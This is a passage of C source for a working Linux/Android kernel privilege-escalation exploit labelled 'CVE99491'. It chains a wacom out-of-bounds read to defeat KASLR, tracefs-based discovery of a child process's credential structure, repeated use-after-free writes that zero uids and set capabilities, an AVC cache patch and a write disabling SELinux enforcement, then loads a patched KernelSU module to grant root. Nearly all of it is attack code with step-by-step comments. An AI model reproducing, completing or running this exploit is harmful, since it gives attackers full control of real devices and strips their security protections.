                    unsigned long long raw[AVC_MAX_CAND];
                    int nr = trace_avc_ptrs(tb, (size_t)tn, (int)getpid(),
                                            raw, AVC_MAX_CAND);

                    ncand = avc_filter_raw_nodes(raw, nr, vnode, nv,
                                                 cand, AVC_MAX_CAND);
                    probe_ok = 1;
                } else {
                    probe_ok = 1;
                }
            }
            free(tb);
            tb = NULL;
b_report:
            if (trace_active) {
                (void)trace_wr(TR_PATH "/tracing_on", "0");
                trace_active = 0;
            }
            if (probes_ready) {
                avc_probes_cleanup();
                probes_ready = 0;
            }
            if (efd >= 0) {
                close(efd);
                efd = -1;
            }
            printf("[child] avc trigger pre=%d open=%d errno=%d fsuid=%u "
                   "post=%d probe=%d candidates=%d", pre_enf, open_ok,
                   oerr, fsu, post_enf, probe_ok, ncand);
            for (int k = 0; k < ncand; k++)
                printf(" %#llx", cand[k]);
            printf("\n");
            {
                struct {
                    uint64_t cand[8];
                    uint32_t ncand;
                    uint32_t open_ok;
                    uint32_t oerr;
                    uint32_t fsuid;
                    uint32_t pre_enf;
                    uint32_t post_enf;
                    uint32_t probe_ok;
                } rb;
                int rep_n = ncand > 8 ? 8 : ncand;

                memset(&rb, 0, sizeof(rb));
                for (int k = 0; k < rep_n; k++)
                    rb.cand[k] = cand[ncand - rep_n + k];
                rb.ncand = (uint32_t)rep_n;
                rb.open_ok = (uint32_t)open_ok;
                rb.oerr = (uint32_t)oerr;
                rb.fsuid = fsu;
                rb.pre_enf = (uint32_t)pre_enf;
                rb.post_enf = (uint32_t)post_enf;
                rb.probe_ok = (uint32_t)probe_ok;
                (void)!write(4, &rb, sizeof(rb));
            }
        } else if (c == 'R') {
            uint32_t enf = 0xffffffffu;
            int ef = open("/sys/fs/selinux/enforce", O_WRONLY);

            if (ef >= 0) {
                (void)!write(ef, "0", 1);
                close(ef);
                sleep_ms_exact(1);
            }
            enf = (uint32_t)selinux_enforce_now();
            printf("[child] avc retry enforce=%u\n", enf);
            (void)!write(4, &enf, sizeof(enf));
        } else if (c == 'Q') {
            _exit(0);
        }
    }
}

static int read_full(int fd, void *buf, size_t n) {
    unsigned char *p = buf;
    size_t got = 0;
    while (got < n) {
        ssize_t r = read(fd, p + got, n - got);
        if (r < 0 && errno == EINTR)
            continue;
        if (r <= 0)
            return -1;
        got += (size_t)r;
    }
    return 0;
}

/*
 * Fork a child that re-execs this binary in wait mode on `cpu`, so its
 * exec allocates a private committed cred we can leak and then patch.
 * Returns the pid; fd 3 (commands) / fd 4 (status) are handed back.
 */

/*
 * Fork a child that re-execs this binary in wait mode on `cpu`, so its
 * exec allocates a private committed cred we can leak and then patch.
 * Returns the pid; fd 3 (commands) / fd 4 (status) are handed back.
 */
static pid_t spawn_wait_child(int cpu, int *go_out, int *st_out) {
    int go[2], st[2];
    if (pipe(go) != 0)
        return -1;
    if (pipe(st) != 0) {
        close(go[0]);
        close(go[1]);
        return -1;
    }
    pid_t p = fork();
    if (p == 0) {
        char ch;
        int g2, s2;
        close(go[1]);
        close(st[0]);
        (void)cpu;  /* child inherits parent's cpu_set */
        g2 = fcntl(go[0], F_DUPFD, 20);
        s2 = fcntl(st[1], F_DUPFD, 20);
        if (g2 < 0 || s2 < 0)
            _exit(125);
        close(go[0]);
        close(st[1]);
        dup2(g2, 3);
        close(g2);
        dup2(s2, 4);
        close(s2);
        if (read(3, &ch, 1) != 1)
            _exit(126);
        execl("/proc/self/exe", "exp", "wait", (char *)NULL);
        _exit(127);
    }
    if (p < 0) {
        close(go[0]);
        close(go[1]);
        close(st[0]);
        close(st[1]);
        return -1;
    }
    close(go[0]);
    close(st[1]);
    *go_out = go[1];
    *st_out = st[0];
    return p;
}

static void usage(const char *p) {
    fprintf(stderr,
        "usage: %s [--spray N] [--spread N MS] [--cpu SPEC] [--syms PATH]\n"
        "          [--patch-delay MS] [--avc-mode newest|allcand|percan|classic]\n"
        "          [--avc-schedule MODE:ROUNDS[:DELAY],...] [--avc-rounds N]\n"
        "          [--avc-tries N] [--attempts N] [--ksud-mode finit_module|late-load]\n"
        "  Runs the full EXP chain: wacom OOB KASLR leak, kmem-trace cred\n"
        "  discovery, direct vals[] credential patch, AVC-setenforce grant,\n"
        "  patched kernelsu.ko load, ksud install and GRANT_ROOT.\n"
        "  Needs CVE99491_RUN_DIR plus the staged KSU inputs named by\n"
        "  CVE99491_SYMS, CVE99491_KO and CVE99491_LIBKSUD (--syms overrides).\n",
        p);
}

static int parse_long_range(const char *s, long min, long max,
                            long *out) {
    char *end = NULL;
    long v;

    if (!s || !*s)
        return -1;
    errno = 0;
    v = strtol(s, &end, 10);
    if (errno != 0 || end == s || *end != 0 || v < min || v > max)
        return -1;
    *out = v;
    return 0;
}

static int parse_avc_mode_name(const char *m) {
    if (!strcmp(m, "newest"))
        return 0;
    if (!strcmp(m, "allcand"))
        return 1;
    if (!strcmp(m, "percan"))
        return 2;
    if (!strcmp(m, "classic"))
        return 3;
    return -1;
}

static const char *avc_mode_name(int m) {
    if (m == 0)
        return "newest";
    if (m == 1)
        return "allcand";
    if (m == 2)
        return "percan";
    return "classic";
}

static int parse_cpu_spec(const char *spec, int *mask_out) {
    char cbuf[64];
    int mask = 0;
    size_t sl = strlen(spec);
    char *save = NULL;
    char *tok;

    if (sl == 0 || sl >= sizeof(cbuf))
        return -1;
    memcpy(cbuf, spec, sl + 1);
    for (tok = strtok_r(cbuf, ",", &save); tok;
         tok = strtok_r(NULL, ",", &save)) {
        char *dash = strchr(tok, '-');

        if (dash) {
            char abuf[16];
            long a, b;
            size_t alen;

            if (dash == tok || dash[1] == 0 || strchr(dash + 1, '-'))
                return -1;
            alen = (size_t)(dash - tok);
            if (alen >= sizeof(abuf))
                return -1;
            memcpy(abuf, tok, alen);
            abuf[alen] = 0;
            if (parse_long_range(abuf, 0, 7, &a) != 0 ||
                parse_long_range(dash + 1, 0, 7, &b) != 0 || a > b)
                return -1;
            for (long c = a; c <= b; c++)
                mask |= 1 << c;
        } else {
            long c;

            if (parse_long_range(tok, 0, 7, &c) != 0)
                return -1;
            mask |= 1 << c;
        }
    }
    if (mask == 0)
        return -1;
    *mask_out = mask;
    return 0;
}

int main(int argc, char **argv) {
    if (cve99491_init_paths() != 0) {
        fprintf(stderr, "[-] CVE99491_RUN_DIR missing or invalid\n");
        return 1;
    }
    if (argc > 1 && !strcmp(argv[1], "wait"))
        return wait_child_main();

    /* diting: leak-only stage (validates the ToolSerial OOB + evdev read
     * before any kernel write). */
    if (argc > 1 && !strcmp(argv[1], "rootserver"))
        return rootserver_main();
    if (argc > 1 && !strcmp(argv[1], "leak")) {
        int lcpu = 0;
        unsigned llo = 0, lhi = 0;
        int lok = 0;

        for (int i = 2; i < argc; i++) {
            if (!strcmp(argv[i], "--cpu")) {
                long lv;

                if (i + 1 >= argc ||
                    parse_long_range(argv[++i], 0, CPU_SETSIZE - 1,
                                     &lv) != 0) {
                    fprintf(stderr, "[-] invalid --cpu value\n");
                    return 2;
                }
                lcpu = (int)lv;
            } else {
                fprintf(stderr, "[-] unknown leak option: %s\n", argv[i]);
                return 2;
            }
        }
        if (pin_cpu_exact(lcpu, "leak") != 0) {
            fprintf(stderr, "[-] leak: cpu%d pin not verified\n", lcpu);
            return 1;
        }
        for (int a = 0; a < 4 && !lok; a++) {
            if (a)
                usleep(200000);
            if (leak_word(2288, &llo) == 0 && leak_word(2289, &lhi) == 0)
                lok = 1;
        }
        if (!lok) {
            fprintf(stderr, "[-] KASLR leak failed\n");
            return 1;
        }
        {
            unsigned long long worker = ((unsigned long long)lhi << 32) | llo;
            unsigned long long slide = worker - SYM_UHID_WORKER;

            printf("[+] worker.func = %#llx  slide = %#llx\n", worker, slide);
            /* KASLR slide is 2 MiB aligned, so the low 12 bits of the
             * leaked cfi_jt must still match the link-time address. */
            return ((worker >> 48) == 0xffff &&
                    (worker & 0xfff) == (SYM_UHID_WORKER & 0xfff)) ? 0 : 1;
        }
    }
    /* diting: tracefs trigger smoke test. */
    if (argc > 1 && !strcmp(argv[1], "trace")) {
        int rc = trace_prepare();

        printf("trace_prepare=%d\n", rc);
        return rc ? 1 : 0;
    }

    setvbuf(stdout, NULL, _IONBF, 0);

    long spray_n = 4096, spread_ms = 300;
    long patch_delay_ms = 30;
    long avc_mode = 0;   /* 0=newest, 1=allcand, 2=percan, 3=classic */
    long ksud_mode = 0;  /* 0=finit_module, 1=late-load */
    long attempts = 4;
    long avc_tries = 0;  /* 0=auto: newest 4, percan 2, hybrid 1 */
    struct avc_sched_entry { int mode; int delay_ms; };
    struct avc_sched_entry avc_sched[32];
    int avc_sched_n = 0;
    int cpu = 1;  /* bitmask; default CPU0 */
    const char *syms = NULL;

    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--spray")) {
            if (i + 1 >= argc ||
                parse_long_range(argv[++i], 1, 65536, &spray_n) != 0) {
                fprintf(stderr, "[-] invalid --spray value (1..65536)\n");
                return 2;
            }
        } else if (!strcmp(argv[i], "--spread")) {
            long s_n, s_ms;

            if (i + 2 >= argc ||
                parse_long_range(argv[i + 1], 1, 65536, &s_n) != 0 ||
                parse_long_range(argv[i + 2], 1, 60000, &s_ms) != 0) {
                fprintf(stderr, "[-] invalid --spread values\n");
                return 2;
            }
            spray_n = s_n;
            spread_ms = s_ms;
            i += 2;
        } else if (!strcmp(argv[i], "--cpu")) {
            if (i + 1 >= argc || parse_cpu_spec(argv[++i], &cpu) != 0) {
                fprintf(stderr, "[-] invalid --cpu spec (e.g. 0-7, 0,2)\n");
                return 2;
            }
        } else if (!strcmp(argv[i], "--syms")) {
            if (i + 1 >= argc || !argv[++i][0] ||
                strlen(argv[i]) >= 480) {
                fprintf(stderr, "[-] invalid --syms path\n");
                return 2;
            }
            syms = argv[i];
        } else if (!strcmp(argv[i], "--patch-delay")) {
            if (i + 1 >= argc ||
                parse_long_range(argv[++i], 0, 500,
                                 &patch_delay_ms) != 0) {
                fprintf(stderr, "[-] invalid --patch-delay (0..500)\n");
                return 2;
            }
        } else if (!strcmp(argv[i], "--avc-mode")) {
            if (i + 1 >= argc ||
                (avc_mode = parse_avc_mode_name(argv[++i])) < 0) {
                fprintf(stderr, "[-] invalid --avc-mode\n");
                return 2;
            }
        } else if (!strcmp(argv[i], "--avc-schedule")) {
            char *sv, *pp;

            if (i + 1 >= argc) {
                fprintf(stderr, "[-] missing --avc-schedule value\n");
                return 2;
            }
            sv = argv[++i];
            pp = sv;
            if (*pp) {
                for (;;) {
                    char *cm, *c1, *c2, *delay_s;
                    size_t tl;
                    char tk[64];
                    int md;
                    long rp, dm = -1;

                    if (avc_sched_n >= 16) {
                        fprintf(stderr, "[-] --avc-schedule: too many rounds\n");
                        return 2;
                    }
                    cm = strchr(pp, ',');
                    tl = cm ? (size_t)(cm - pp) : strlen(pp);
                    if (tl == 0 || tl >= sizeof(tk)) {
                        fprintf(stderr, "[-] --avc-schedule: bad entry\n");
                        return 2;
                    }
                    memcpy(tk, pp, tl);
                    tk[tl] = 0;
                    c1 = strchr(tk, ':');
                    if (!c1) {
                        fprintf(stderr, "[-] --avc-schedule: "
                                "use mode:rounds[:delay]\n");
                        return 2;
                    }
                    *c1 = 0;
                    c2 = strchr(c1 + 1, ':');
                    delay_s = NULL;
                    if (c2) {
                        *c2 = 0;
                        delay_s = c2 + 1;
                    }
                    md = parse_avc_mode_name(tk);
                    if (md < 0 ||
                        parse_long_range(c1 + 1, 1, 16, &rp) != 0 ||
                        (delay_s && parse_long_range(delay_s, 0, 500,
                                                     &dm) != 0) ||
                        avc_sched_n + (int)rp > 16) {
                        fprintf(stderr, "[-] --avc-schedule: invalid entry\n");
                        return 2;
                    }
                    for (long rr = 0; rr < rp; rr++) {
                        avc_sched[avc_sched_n].mode = md;
                        avc_sched[avc_sched_n].delay_ms = (int)dm;
                        avc_sched_n++;
                    }
                    if (!cm)
                        break;
                    pp = cm + 1;
                    if (!*pp) {
                        fprintf(stderr, "[-] --avc-schedule: trailing comma\n");
                        return 2;
                    }
                }
            }
        } else if (!strcmp(argv[i], "--avc-rounds") ||
                   !strcmp(argv[i], "--attempts")) {
            if (i + 1 >= argc ||
                parse_long_range(argv[++i], 1, 16, &attempts) != 0) {
                fprintf(stderr, "[-] invalid --avc-rounds/--attempts (1..16)\n");
                return 2;
            }
        } else if (!strcmp(argv[i], "--avc-tries")) {
            if (i + 1 >= argc ||
                parse_long_range(argv[++i], 0, 16, &avc_tries) != 0) {
                fprintf(stderr, "[-] invalid --avc-tries (0..16)\n");
                return 2;
            }
        } else if (!strcmp(argv[i], "--ksud-mode")) {
            char *m;

            if (i + 1 >= argc) {
                fprintf(stderr, "[-] missing --ksud-mode value\n");
                return 2;
            }
            m = argv[++i];
            if (!strcmp(m, "finit_module"))
                ksud_mode = 0;
            else if (!strcmp(m, "late-load"))
                ksud_mode = 1;
            else {
                fprintf(stderr, "[-] invalid --ksud-mode\n");
                return 2;
            }
        } else {
            usage(argv[0]);
            return 2;
        }
    }

#ifndef CVE99491_NO_KSU
    if (syms == NULL || !syms[0])
        syms = getenv("CVE99491_SYMS");
    if (syms == NULL || syms[0] != '/' || strlen(syms) >= 480) {
        fprintf(stderr, "[-] missing CVE99491_SYMS or --syms\n");
        return 2;
    }
    {
        struct stat sst;

        if (lstat(syms, &sst) != 0 || !S_ISREG(sst.st_mode) ||
            sst.st_size <= 0) {
            fprintf(stderr, "[-] invalid --syms file\n");
            return 2;
        }
    }
#endif

    printf("[*] spray=%ld spread=%ldms\n", spray_n, spread_ms);

    /* Coordination/proof files are recreated per run inside the private
     * directory; a stale go.flag would let the child leave its wait loop
     * early. */
    unlink_warn(g_cve99491_go_flag);
    unlink_warn(g_cve99491_ksu_cfg);
    unlink_warn(g_cve99491_child_out);
    unlink_warn(g_cve99491_exec_out);
    unlink_warn(g_cve99491_sh_out);
    unlink_warn(g_cve99491_ksu_out);
    /* The final stage runs with fsuid 0 after the credential patch and
     * cannot create files in this 0711 directory (other has x only).
     * Pre-create the logs with owner-only mode so its opens keep working
     * past the fsuid change. */
    {
        static const char *logs_g[4];

        logs_g[0] = g_cve99491_child_out;
        logs_g[1] = g_cve99491_exec_out;
        logs_g[2] = g_cve99491_sh_out;
        logs_g[3] = g_cve99491_ksu_out;
        for (unsigned i = 0; i < 4; i++) {
            int lf = open(logs_g[i], O_CREAT | O_WRONLY | O_TRUNC |
                          O_NOFOLLOW | O_CLOEXEC, 0600);

            if (lf < 0) {
                fprintf(stderr, "[-] cannot create %s errno=%d\n",
                        logs_g[i], errno);
                return 1;
            }
            if (fchmod(lf, 0600) != 0)
                fprintf(stderr, "[-] chmod %s failed errno=%d\n",
                        logs_g[i], errno);
            if (close(lf) != 0) {
                fprintf(stderr, "[-] close %s failed errno=%d\n",
                        logs_g[i], errno);
                return 1;
            }
        }
    }

    {
        cpu_set_t set, rb;
        int want = 0, got = 0;

        CPU_ZERO(&set);
        for (int c = 0; c < 8; c++) {
            if (cpu & (1 << c)) {
                CPU_SET(c, &set);
                want++;
            }
        }
        if (sched_setaffinity(0, sizeof(set), &set) != 0) {
            perror("sched_setaffinity");
            return 1;
        }
        CPU_ZERO(&rb);
        if (sched_getaffinity(0, sizeof(rb), &rb) != 0) {
            perror("sched_getaffinity");
            return 1;
        }
        for (int c = 0; c < 8; c++)
            if ((cpu & (1 << c)) && CPU_ISSET(c, &rb))
                got++;
        if (!got) {
            fprintf(stderr, "[-] affinity read-back is empty\n");
            return 1;
        }
        if (got != want) {
            fprintf(stderr,
                    "[!] affinity read-back dropped %d of %d requested CPU(s):",
                    want - got, want);
            for (int c = 0; c < 8; c++)
                if (CPU_ISSET(c, &rb))
                    fprintf(stderr, " %d", c);
            fprintf(stderr, "\n");
        }
    }

    /* 1. KASLR: worker.func low/high through the wacom OOB read. */
    unsigned lo = 0, hi = 0;
    int leak_ok = 0;

    for (int a = 0; a < 4 && !leak_ok; a++) {
        if (a)
            usleep(200000);
        if (leak_word(2288, &lo) == 0 && leak_word(2289, &hi) == 0)
            leak_ok = 1;
    }
    if (!leak_ok) {
        fprintf(stderr, "[-] KASLR leak failed\n");
        return 1;
    }
    unsigned long long worker = ((unsigned long long)hi << 32) | lo;
    unsigned long long slide = worker - SYM_UHID_WORKER;

    printf("[+] worker.func = %#llx  slide = %#llx\n", worker, slide);

    /* 2. Trace window: the world-writable kmem/rss_stat trigger enables
     *    kmem_cache_alloc/kmalloc for the shell; the child's exec then
     *    exposes its committed cred and SELinux blob in the raw ring. */
    if (trace_prepare() != 0) {
        fprintf(stderr, "[-] trace prepare failed\n");
        return 1;
    }
    if (spray_setup() < 0)
        return 1;

    unsigned char *raw = malloc(TRACE_BUF_BYTES);

    if (!raw) {
        fprintf(stderr, "[-] trace buffer alloc failed\n");
        return 1;
    }

    /* 3. Spawn the wait child and capture its exec cred.  The first
     *    allocation of the window is the committed exec cred; a window
     *    with fewer than two cred/blob pairs never contained it. */
    unsigned long long R = 0;
    pid_t child = -1;
    int go = -1, st = -1;

    for (int i = 0; i < 96 && !R; i++) {
        int g = -1, s = -1;
        int hello_ok = 0;
        pid_t c = spawn_wait_child(cpu, &g, &s);

        if (c < 0)
            break;
        trace_reset();
        trace_wr(TR_PATH "/tracing_on", "1");
        (void)!write(g, "A", 1);
        /* The child writes CHILD_HELLO after execve completes, i.e. after
         * prepare_creds allocated and commit_creds installed the live
         * cred.  Waiting for it instead of a fixed sleep puts that
         * allocation in every trace window even under load. */
        {
            uint32_t h = 0;
            int hn = read_full(s, &h, sizeof(h));

            hello_ok = hn == 0 && h == CHILD_HELLO;
            if (!hello_ok)
                printf("[-] child %d exec handshake failed (n=%d)\n",
                       (int)c, hn);
        }
        trace_wr(TR_PATH "/tracing_on", "0");
        /* Read trace from all CPUs (--cpu 0-7): trace_pipe_raw is per-CPU. */
        for (int _rc = 0; _rc < 8; _rc++) {
            long n = trace_read_cpu(_rc, raw, TRACE_BUF_BYTES);
            if (n <= 0) continue;
            (void)trace_cred_ptr(raw, n, (int)c);
            printf("[*] trace cpu=%d pairs=%d\n", _rc, g_npairs);
            if (hello_ok && g_npairs >= 2) {
                R = g_pair_cred[0];
                child = c;
                go = g;
                st = s;
                break;
            }
        }
    }
    free(raw);
    if (!R) {
        fprintf(stderr, "[-] no reachable child cred\n");
        return 1;
    }
    printf("[+] child %d cred = %#llx (direct vals path)\n", (int)child, R);

    /* 4. Locate the live cred with a userspace oracle: a direct vals
     *    store at cred+0x10 leaves sgid = 0x000e0005 and euid = 0,
     *    which the child reports through the status pipe. */
    unsigned long long cand[12], live = 0;
    int nc = 0;

    for (int k = 0; k < g_npairs && nc < 12; k++)
        cand[nc++] = g_pair_cred[k];
    for (int k = 0; k < g_tr_npts && nc < 12; k++) {
        int dup = 0;

        for (int j = 0; j < nc; j++)
            if (cand[j] == g_tr_ptrs[k])
                dup = 1;
        if (!dup)
            cand[nc++] = g_tr_ptrs[k];
    }
    if (!nc)
        cand[nc++] = R;
    printf("[*] probing %d cred candidates (first=%#llx)\n", nc, cand[0]);
    for (int k = 0; k < nc; k++)
        printf("[*] cand[%d]=%#llx\n", k, cand[k]);
    for (int k = 0; k < nc && !live; k++) {
        /* The exec cred is the first allocation in the window; give it
         * more attempts than the aliases. */
        int tries = k == 0 ? 4 : 2;

        for (int t = 0; t < tries && !live; t++) {
            uint32_t eu = 0xffffffffu;

            if (direct_uaf_write(cand[k] + 0x10, spray_n, spread_ms) < 0)
                continue;
            spray_drain();
            if (write(go, "E", 1) != 1)
                break;
            if (read_full(st, &eu, sizeof(eu)) != 0)
                break;
            printf("[*] cand %d/%d try %d euid=%u\n", k + 1, nc, t + 1, eu);
            if (eu == 0)
                live = cand[k];
        }
    }
    if (!live) {
        fprintf(stderr, "[-] no live cred among %d candidates\n", nc);
        return 1;
    }
    R = live;
    printf("[+] live cred %#llx via euid oracle\n", R);

    /* 5. Capabilities: two overlapping stores pin the bits finit_module
     *    (CAP_SYS_MODULE), the enforce write (CAP_MAC_ADMIN) and the
     *    /data/adb opens (CAP_DAC_OVERRIDE) need; a third store keeps
     *    them in cap_bset for exec'd ksud children.  Each store is an
     *    independent UAF fire, so the loop reads eff/bnd back from the
     *    child's /proc/self/status and re-fires only the missing parts.
     *    W3 runs last: its code word is what leaves cap_bset = 0xe. */
    uint64_t caps[6] = { 0, 0, 0, 0, 0, 0 };
    int caps_ok = 0;

    for (int round = 0; round < 8 && !caps_ok; round++) {
        int fired_w2 = 0;
        int need_prm = (caps[2] & 0x0005000e0005000eULL) !=
                       0x0005000e0005000eULL;

        /* W@0x2e gives permitted low = 0xe; W@0x32 adds 0x00050000 but its
         * tail zeroes permitted high bytes 2/3, so W1 at 0x36 must follow
         * whenever either store fires. */
        if (need_prm) {
            if (direct_uaf_write(R + 0x2e, spray_n, spread_ms) < 0) {
                fprintf(stderr, "[-] caps: UAF write failed\n");
                break;
            }
            spray_drain();
            if (direct_uaf_write(R + 0x32, spray_n, spread_ms) < 0) {
                fprintf(stderr, "[-] caps: UAF write failed\n");
                break;
            }
            spray_drain();
        }
        if ((caps[0] & 0x000000000000000eULL) != 0x000000000000000eULL ||
            need_prm) {
            if (direct_uaf_write(R + 0x36, spray_n, spread_ms) < 0) {
                fprintf(stderr, "[-] caps: UAF write failed\n");
                break;
            }
            spray_drain();
        }
        if ((caps[0] & 0x0000000e00050000ULL) != 0x0000000e00050000ULL) {
            if (direct_uaf_write(R + 0x3a, spray_n, spread_ms) < 0) {
                fprintf(stderr, "[-] caps: UAF write failed\n");
                break;
            }
            spray_drain();
            fired_w2 = 1;
        }
        if ((caps[0] & 0x0005000000000000ULL) != 0x0005000000000000ULL ||
            (caps[1] & 0xffffULL) != 0x0eULL || fired_w2) {
            if (direct_uaf_write(R + 0x3e, spray_n, spread_ms) < 0) {
                fprintf(stderr, "[-] caps: UAF write failed\n");
                break;
            }
            spray_drain();
        }
        /* The real uid/gid must match euid/egid, or exec treats the
         * transition as setid-like and cancels ambient: 5.10's
         * __is_setuid() compares new->euid with old->uid (the real uid).
         * The +0x4 zero store also clears gid; +0x18 clears egid (and
         * fsuid, already 0). */
        if (caps[3] != 0) {
            if (direct_uaf_write_syn(R + 0x4, spray_n, spread_ms) < 0) {
                fprintf(stderr, "[-] caps: UAF write failed\n");
                break;
            }
            spray_drain();
        }
        if (caps[5] != 0) {
            if (direct_uaf_write_syn(R + 0x18, spray_n, spread_ms) < 0) {
                fprintf(stderr, "[-] caps: UAF write failed\n");
                break;
            }
            spray_drain();
        }
        memset(caps, 0, sizeof(caps));
        if (write(go, "C", 1) != 1 || read_full(st, caps, sizeof(caps)) != 0)
            break;
        printf("[*] cap_effective=%#llx cap_bnd=%#llx cap_permitted=%#llx "
               "ruid=%llu rgid=%llu egid=%llu\n",
               (unsigned long long)caps[0], (unsigned long long)caps[1],
               (unsigned long long)caps[2], (unsigned long long)caps[3],
               (unsigned long long)caps[4], (unsigned long long)caps[5]);
        if (caps[0] == 0x0005000e0005000eULL &&
            (caps[1] & 0xffffULL) == 0x0eULL &&
            (caps[2] & caps[0]) == caps[0] &&
            caps[3] == 0 && caps[4] == 0 && caps[5] == 0)
            caps_ok = 1;
    }
    if (!caps_ok) {
        fprintf(stderr, "[-] caps incomplete (eff=%#llx bnd=%#llx)\n",
                (unsigned long long)caps[0], (unsigned long long)caps[1]);
        if (go >= 0) {
            char q = 'Q';

            (void)!write(go, &q, 1);
        }
        _exit(1);
    }

#ifndef CVE99491_NO_KSU
    /* 6. Hand the KSU stage its slide and symbol path; the command pipe
     *    is dead after the domain move, so it is a file. */
    {
        int kf = open(g_cve99491_ksu_cfg,
                      O_CREAT | O_WRONLY | O_TRUNC | O_NOFOLLOW | O_CLOEXEC,
                      0666);
        int cfg_bad = 0;

        if (kf < 0) {
            fprintf(stderr, "[-] ksu.cfg open failed errno=%d\n", errno);
            cfg_bad = 1;
        } else {
            char kb[512];
            int kn = snprintf(kb, sizeof kb, "inline %#llx %s %s\n", slide,
                              syms, ksud_mode ? "late-load" : "finit_module");

            if (kn < 0 || (size_t)kn >= sizeof kb) {
                fprintf(stderr, "[-] ksu.cfg entry too long (syms=%s)\n",
                        syms);
                cfg_bad = 1;
            } else if (write(kf, kb, (size_t)kn) != kn) {
                fprintf(stderr, "[-] ksu.cfg write failed errno=%d\n",
                        errno);
                cfg_bad = 1;
            }
            if (close(kf) != 0) {
                fprintf(stderr, "[-] ksu.cfg close failed errno=%d\n",
                        errno);
                cfg_bad = 1;
            }
        }
        if (cfg_bad) {
            if (go >= 0) {
                char q = 'Q';

                (void)!write(go, &q, 1);
            }
            _exit(1);
        }
    }
#else
    (void)syms;
#endif

    /* 7. AVC grant: fsuid 0 lets the child open the root-owned enforce
     *    file through the owner DAC bits; its denied write allocates the
     *    security:setenforce decision node.  AVD_FLAGS_PERMISSIVE
     *    (node+28) makes avc_denied() return 0 for that cached decision,
     *    so the child's own setenforce store is allowed and no
     *    selinux_state memory is touched. */
    int final_stage_ok = 0;

    int avc_ok = 0;
    long avc_t0_ms = now_ms();
    int avc_rounds_done = 0;
    uint64_t avc_used[128];
    int avc_used_n = 0;
    uint64_t avc_pending[8];
    int avc_pending_n = 0;

#ifndef CVE99491_NO_KSU
    setenv("KSUD_MODE", ksud_mode ? "late-load" : "finit_module", 1);
    if (ksu_preprepare_module(slide, syms) != 0)
        printf("[-] module pre-patch failed\n");
#endif
    if (avc_direct_uaf_write_syn(R + 0x1c, spray_n, spread_ms) < 0) {
        fprintf(stderr, "[-] avc: fsuid zero write failed\n");
        if (go >= 0) {
            char q = 'Q';
            (void)!write(go, &q, 1);
        }
        _exit(1);
    }
    spray_drain();
    if (attempts < 1)
        attempts = 4;
    else if (attempts > 16)
        attempts = 16;
    int avc_max_rounds = (avc_sched_n > 0) ? avc_sched_n : (int)attempts;
    if (avc_max_rounds < 1)
        avc_max_rounds = 4;
    else if (avc_max_rounds > 16)
        avc_max_rounds = 16;
    if (avc_sched_n > 0)
        printf("[*] avc: max_rounds=%d (hybrid schedule) "
               "avc_tries=%ld (0=auto)\n",
               avc_max_rounds, avc_tries);
    else
        printf("[*] avc: max_rounds=%d (avc_rounds=%ld) "
               "avc_tries=%ld (0=auto)\n",
               avc_max_rounds, attempts, avc_tries);
    for (int round = 0; round < avc_max_rounds && !avc_ok; round++) {
        struct {
            uint64_t cand[8];
            uint32_t ncand;
            uint32_t open_ok;
            uint32_t oerr;
            uint32_t fsuid;
            uint32_t pre_enf;
            uint32_t post_enf;
            uint32_t probe_ok;
        } rb;
        uint32_t enf = 0xffffffffu;
        int trig_try;
        int b_done = 0;
        int b_rc = 0;   /* 0=have candidates, 1=skip round, 2=stop */

        avc_rounds_done++;
        for (trig_try = 0; trig_try < 5; trig_try++) {
            memset(&rb, 0, sizeof(rb));
            if (write(go, "B", 1) != 1) {
                b_rc = 2;
                break;
            }
            if (read_full(st, &rb, sizeof(rb)) != 0) {
                b_rc = 2;
                break;
            }
            printf("[*] avc: round %d pre=%u open=%u errno=%u fsuid=%u "
                   "post=%d probe=%u candidates=%u", round + 1,
                   rb.pre_enf, rb.open_ok, rb.oerr, rb.fsuid,
                   (int)rb.post_enf, rb.probe_ok, rb.ncand);
            for (unsigned k = 0; k < rb.ncand && k < 8; k++)
                printf(" %#llx", (unsigned long long)rb.cand[k]);
            printf("\n");
            if (rb.pre_enf != 1) {
                printf("[-] avc: enforce was not 1 before trigger "
                       "(pre=%u post=%d); refusing to patch\n",
                       rb.pre_enf, (int)rb.post_enf);
                b_rc = 2;
                break;
            }
            if (!rb.open_ok) {
                if (avc_direct_uaf_write_syn(R + 0x1c, spray_n, spread_ms) < 0)
                    fprintf(stderr, "[-] avc: UAF write failed\n");
                spray_drain();
                b_rc = 1;
                break;
            }
            if (!rb.probe_ok) {
                printf("[-] avc: kprobe verification unavailable or trace "
                       "unverified; refusing to patch\n");
                b_rc = 2;
                break;
            }
            if (rb.pre_enf != 1 || rb.post_enf != 1) {
                printf("[-] avc: setenforce write was not denied "
                       "(pre=%u post=%u); refusing to patch\n",
                       rb.pre_enf, rb.post_enf);
                b_rc = 2;
                break;
            }
            if (rb.ncand && rb.cand[0]) {
                b_done = 1;
                break;
            }
            if (avc_sched_n > 0 && avc_pending_n > 0 && trig_try < 4) {
                int inv_ok = 0;

                printf("[*] avc: no fresh candidate; re-invalidating "
                       "previous key(s) (%d/5)\n", trig_try + 1);
                for (int k = 0; k < avc_pending_n; k++) {
                    if (avc_direct_uaf_write_syn(avc_pending[k], spray_n,
                                             spread_ms) < 0)
                        break;
                    spray_drain();
                    inv_ok++;
                }
                if (inv_ok != avc_pending_n) {
                    fprintf(stderr, "[-] avc: key invalidate failed\n");
                    b_rc = 2;
                    break;
                }
                continue;
            }
            printf("[-] avc: no candidate node\n");
            b_rc = 2;
            break;
        }
        if (b_rc == 1)
            continue;
        if (b_rc == 2 || !b_done)
            break;
        if (!rb.ncand || !rb.cand[0]) {
            printf("[-] avc: no candidate node\n");
            break;
        }
        /* AVC mode dispatch:
         *   0 = newest (patch newest cand only)
         *   1 = allcand (patch all candidates then R)
         *   2 = percan (per-candidate retry with R)
         *   3 = classic (single node, upstream style)
         * In hybrid mode (--avc-schedule) every scheduled entry gets its
         * own fresh AVC candidate(s) and runs the same mode logic as a
         * standalone mode: a failed stage invalidates the key fields
         * (ssid/tsid) of every candidate it received, so the next B
         * trigger misses the cache and allocates a new avc_node at a new
         * address.  Candidates are never cached or reused. */
        {
            int rep_n = (int)(rb.ncand > 8 ? 8 : rb.ncand);
            int cur_mode = avc_mode;
            int cur_delay = patch_delay_ms;
            int hybrid = avc_sched_n > 0;
            if (hybrid) {
                int fresh_n = 0;

                if (rep_n <= 0 || !rb.cand[0]) {
                    printf("[-] avc: no candidate node\n");
                    break;
                }
